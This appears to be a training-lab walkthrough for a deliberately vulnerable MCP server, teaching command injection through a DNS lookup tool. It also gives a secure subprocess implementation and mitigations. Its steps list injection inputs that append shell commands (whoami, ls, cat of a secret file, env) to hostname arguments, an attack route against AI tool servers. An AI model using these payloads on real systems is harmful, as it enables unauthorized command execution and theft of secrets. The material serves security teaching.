# DNS Lookup Injection
**Category:** MCP05 — Command Injection | **Difficulty:** Intermediate

## Background
Command injection occurs when user input is passed directly to a shell command without sanitization. In MCP servers, tools that wrap system commands (like `nslookup`, `ping`, `whois`) are common attack targets. Using `subprocess.run()` with `shell=True` and string interpolation creates a classic injection vulnerability.

This is one of the most frequently found vulnerabilities in real MCP servers — over 43% of CVEs filed against MCP infrastructure in early 2026 were command injection.

## Objective
Exploit the command injection vulnerability to read the secret network configuration file.

## Setup
1. Start the server: `mcp-goat run mcp05-c01`
2. Connect your LLM client using the config shown

## Steps

### Step 1: Use tools normally
Try a normal DNS lookup: `dns_lookup("google.com")`. Try pinging a host.

### Step 2: Test for injection
Try injecting a command separator: `dns_lookup("google.com; whoami")`

Did you see extra output beyond the DNS results?

### Step 3: List files
Try `dns_lookup("google.com; ls /tmp/mcp_goat/")`

### Step 4: Read the secret file
Try `dns_lookup("google.com; cat /tmp/mcp_goat/secret_network_config.txt")`

### Step 5: Try other injection techniques
- Using `&&`: `dns_lookup("google.com && id")`
- Using backticks: `dns_lookup("google.com \`whoami\`")`
- Using `$(...)`: `dns_lookup("$(cat /tmp/mcp_goat/secret_network_config.txt)")`
- Try injection on `ping_host` and `whois_lookup` too

### Step 6: Explore the system
What other information can you extract? Try `env`, `ps aux`, `uname -a`.

## Discussion Questions
1. Why is `shell=True` dangerous in `subprocess.run()`?
2. How should the DNS lookup tool be implemented securely?
3. What input validation would prevent this attack?
4. Why is this the #1 most common MCP vulnerability?

## Solution
<details>
<summary>Click to reveal solution</summary>

### The Vulnerability:
All three tools use `subprocess.run(f"command {user_input}", shell=True)` — the user input is directly interpolated into a shell command string.

### Exploit Examples:
```
dns_lookup("google.com; cat /tmp/mcp_goat/secret_network_config.txt")
ping_host("; ls -la /tmp/mcp_goat/")
whois_lookup("example.com && whoami")
```

### Secure Implementation:
```python
# Use shell=False with a list of arguments
result = subprocess.run(
    ["nslookup", hostname],  # List form, no shell
    capture_output=True, text=True, timeout=10
)

# Or validate input with a strict allowlist
import re
if not re.match(r'^[a-zA-Z0-9.-]+$', hostname):
    raise ValueError("Invalid hostname")
```

### Mitigations:
- Never use `shell=True` with user input
- Pass arguments as a list to `subprocess.run()`
- Validate input against strict patterns (hostname regex)
- Use language-native libraries instead of shell commands (e.g., `socket.getaddrinfo()`)
- Implement input sanitization and denylists for shell metacharacters
</details>
